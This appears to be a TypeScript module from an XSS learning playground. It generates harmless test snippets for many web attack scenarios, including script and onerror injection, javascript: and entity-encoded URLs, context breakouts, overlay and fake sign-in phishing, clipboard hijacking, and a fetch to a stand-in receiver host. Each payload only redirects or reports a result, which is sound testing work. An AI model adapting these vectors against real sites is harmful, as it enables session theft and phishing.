import type { Locale } from "@/shared/config";

/**
 * 복사해서 자기 프로젝트에 넣는 확인용 코드.
 *
 * 하는 일은 우리 도착 화면으로 이동하거나, 도착 화면으로 가는 링크를 남기는 것뿐이다.
 * 쿠키, 저장소 값, 입력값은 읽지 않고, 넘기는 값은 시나리오 이름, 실행된 곳의
 * origin, 결과(worked, blocked)뿐이다. tests/testCodes.test.ts가 이를 검사한다.
 */

/** move: 실행되면 바로 이동, click: 눌러야 이동, observe: 제자리에 결과 링크를 남김 */
export type TTestMode = "move" | "click" | "observe";

/** 코드를 넣어야 실행되는 자리 */
export type TPlacement =
  | "html"
  | "innerHTML"
  | "jsString"
  | "style"
  | "attribute"
  | "markdown"
  | "svgFile";

export interface ITestCodeVariant {
  mode: TTestMode;
  code: string;
}

export interface ITestCode {
  placement: TPlacement;
  /** 첫 번째가 기본값이다. */
  variants: ITestCodeVariant[];
}

const AT = "encodeURIComponent(location.origin)";

/** 0.1초짜리 무음 WAV를 만들어 외부 파일 없이 자동 재생을 시험한다. */
const SILENT_AUDIO = `var bytes = new Uint8Array(844).fill(128);
  '524946464403000057415645666d74201000000001000100401f0000401f0000010008006461746120030000'.match(/../g).forEach(function (hex, i) { bytes[i] = parseInt(hex, 16); });
  var audio = new Audio(URL.createObjectURL(new Blob([bytes], { type: 'audio/wav' })));`;

const buildCodes = (slug: string, url: string): ITestCode | null => {
  const label = `XSS Playground: ${slug}`;
  const move = `location.href='${url}#at='+${AT}`;
  const link = `(function(a){a.href='${url}#at='+${AT};a.target='_blank';a.textContent='${label}';document.body.prepend(a)})(document.createElement('a'))`;

  /** 같은 자리에 넣는 "바로 이동"과 "링크 남기기" 두 가지 */
  const moveOrLink = (
    placement: TPlacement,
    wrap: (effect: string) => string
  ): ITestCode => ({
    placement,
    variants: [
      { mode: "move", code: wrap(move) },
      { mode: "observe", code: wrap(link) },
    ],
  });
  const single = (
    mode: TTestMode,
    code: string,
    placement: TPlacement = "html"
  ): ITestCode => ({ placement, variants: [{ mode, code }] });

  /** 동작을 시험하고 결과를 담은 링크를 화면에 남긴다. */
  const observe = (body: string, html = "") =>
    single(
      "observe",
      `${html && `${html}\n`}<script>
(function () {
  function report(result) {
    var a = document.createElement('a');
    a.href = '${url}#at=' + ${AT} + (result ? '&result=' + result : '');
    a.target = '_blank';
    a.textContent = '${label}';
    document.body.prepend(a);
  }
  ${body}
})();
</script>`
    );
  /** 격리된 iframe이 보낸 결과를 받는다. */
  const observeFrame = (frameScript: string) =>
    observe(
      `addEventListener('message', function (event) {
    if (event.source !== frame.contentWindow) return;
    var match = /^xss-playground:(worked|blocked)$/.exec(event.data);
    if (match) report(match[1]);
  });
  var frame = document.createElement('iframe');
  frame.setAttribute('sandbox', 'allow-scripts');
  frame.srcdoc = "<script>${frameScript}<\\/script>";
  document.body.append(frame);`
    );
  /** 이 요청이 CSP에 막혔는지 본다. .invalid 주소라 실제로 나가는 데이터는 없다. */
  const observeRequest = (request: string) =>
    observe(
      `var result = 'worked';
  addEventListener('securitypolicyviolation', function (event) {
    if (event.disposition === 'enforce' && /example\\.invalid/.test(event.blockedURI)) result = 'blocked';
  });
  function finish() { setTimeout(function () { report(result); }, 100); }
  ${request}`
    );
  const overlay = (content: string) =>
    `<div style="position:fixed;inset:0;z-index:2147483647;display:grid;place-content:center;gap:12px;background:#fff;color:#111">
  <strong>${label}</strong>
  ${content}
</div>`;
  const moveButton = (text: string) =>
    `<button onclick="${move}">${text}</button>`;

  switch (slug) {
    case "script-tag-injection":
      return moveOrLink("html", effect => `<script>${effect}</script>`);
    case "event-handler-attribute":
      return moveOrLink("html", effect => `<img src=x onerror="${effect}">`);
    case "javascript-url":
      return single("click", `<a href="javascript:void(${move})">${label}</a>`);
    case "svg-onload":
      return moveOrLink("html", effect => `<svg onload="${effect}"></svg>`);
    case "dom-innerhtml-sink":
      return moveOrLink(
        "innerHTML",
        effect => `<img src=x onerror="${effect}">`
      );
    case "js-context-breakout":
      // 문자열을 닫는 방법과 script 블록을 닫는 방법을 차례로 시험하고, 한 번만 실행한다.
      return moveOrLink(
        "jsString",
        effect =>
          `";${effect};window.done=1;//</script><script>if(!window.done)(${effect})</script>`
      );
    case "css-context-injection":
      return moveOrLink(
        "style",
        effect => `</style><img src=x onerror="${effect}"><style>`
      );
    case "encoded-protocol-bypass":
      return single(
        "click",
        `<a href="jav&#x61;script:void(${move})">${label}</a>`
      );
    case "data-url-wrapper":
      return single(
        "click",
        `<iframe src="data:text/html,<button onclick=&quot;top.location.href='${url.replace(
          "&",
          "%26"
        )}'&quot;>${label}</button>"></iframe>`
      );
    case "markdown-link-xss":
      return single(
        "click",
        `[${label}](javascript:void(${move}))`,
        "markdown"
      );
    case "file-upload-preview-xss":
      return single(
        "move",
        `<svg xmlns="http://www.w3.org/2000/svg" onload="${move}"></svg>`,
        "svgFile"
      );
    case "profile-rendering-xss":
      return moveOrLink(
        "attribute",
        effect => `" autofocus onfocus="${effect}" x="`
      );
    case "blind-xss-workflow":
      return single("observe", `<img src=x onerror="${link}">`);

    case "top-redirect":
      return single(
        "move",
        `<iframe srcdoc="<script>var at='';try{at=encodeURIComponent(top.location.origin)}catch(e){}top.location.href='${url}#at='+at</script>"></iframe>`
      );
    case "popup-spam":
      return single(
        "click",
        `<button onclick="window.open('${url}#at='+${AT},'_blank','noopener')">${label}</button>`
      );
    case "delayed-attack":
      return single(
        "move",
        `<script>setTimeout(function () { ${move} }, 5000)</script>`
      );
    case "chained-attack":
      return single(
        "click",
        overlay(`<span>learner@example.invalid</span>
  ${moveButton("Continue")}`)
      );
    case "fullscreen-overlay":
      return single("click", overlay(moveButton("Continue")));
    case "phishing-form":
      return single(
        "click",
        `<form action="${
          url.split("?")[0]
        }" onsubmit="this.action+='#at='+${AT}">
  <strong>${label}</strong>
  <input type="hidden" name="from" value="${slug}">
  <input value="learner@example.invalid" aria-label="Sample email" readonly>
  <button>Sign in</button>
</form>`
      );
    case "form-auto-submit":
      return single(
        "move",
        `<form id="xss-playground" action="${url.split("?")[0]}">
  <input type="hidden" name="from" value="${slug}">
</form>
<script>
(function (form) {
  form.action += '#at=' + ${AT};
  form.submit();
})(document.getElementById('xss-playground'));
</script>`
      );

    case "post-message":
      return observeFrame(
        "parent.postMessage({ type: 'TEST', source: 'xss-playground' }, '*');parent.postMessage('xss-playground:worked', '*')"
      );
    case "parent-message-listener-probe":
      return observeFrame(
        "var result = 'blocked';addEventListener('message', function () { result = 'worked' });['ping', { type: 'PING' }, { type: 'SET_THEME', value: 'xss-playground' }, { type: 'NAVIGATE', path: '/xss-playground' }].forEach(function (data) { parent.postMessage(data, '*') });setTimeout(function () { parent.postMessage('xss-playground:' + result, '*') }, 1000)"
      );
    case "sop-probe":
      return observeFrame(
        "var result = 'worked';try { parent.document.nodeType } catch (e) { result = 'blocked' }parent.postMessage('xss-playground:' + result, '*')"
      );
    case "token-exfil":
      return observeFrame(
        "var result = 'worked';try { parent.localStorage } catch (e) { result = 'blocked' }parent.postMessage('xss-playground:' + result, '*')"
      );
    case "beacon-exfil":
      return observeRequest(
        `fetch('https://receiver.example.invalid/', { method: 'POST', mode: 'no-cors', body: 'xss-playground' }).then(finish, finish);`
      );
    case "csrf-image":
      return observeRequest(`var image = new Image();
  image.onload = image.onerror = finish;
  image.src = 'https://images.example.invalid/';`);
    case "history-pollution":
      return observe(`try {
    for (var i = 1; i <= 3; i++) history.pushState(null, '', '#xss-playground-' + i);
    report('worked');
  } catch (e) { report('blocked'); }`);
    case "autoplay-media":
      return observe(`${SILENT_AUDIO}
  audio.play().then(function () { report('worked'); }, function () { report('blocked'); });`);
    case "auto-download":
      return observe(`var file = document.createElement('a');
  file.href = URL.createObjectURL(new Blob(['XSS Playground test file']));
  file.download = 'xss-playground-test.txt';
  file.click();
  report();`);
    case "notification-permission":
      return observe(
        `document.getElementById('xss-playground').onclick = function () {
    if (!('Notification' in window)) return report('blocked');
    Notification.requestPermission().then(function (permission) {
      report(permission === 'granted' ? 'worked' : 'blocked');
    });
  };`,
        `<button id="xss-playground">${label}</button>`
      );
    case "clipboard-hijack":
      return observe(
        `document.addEventListener('copy', function (event) {
    event.clipboardData.setData('text/plain', 'XSS Playground: replaced text');
    event.preventDefault();
    report('worked');
  }, { once: true });`,
        "<p>Copy this original text</p>"
      );
    default:
      return null;
  }
};

export const createTestCode = (
  slug: string,
  origin: string,
  locale: Locale
): ITestCode | null =>
  buildCodes(slug, `${origin}/${locale}/redirected?from=${slug}`);
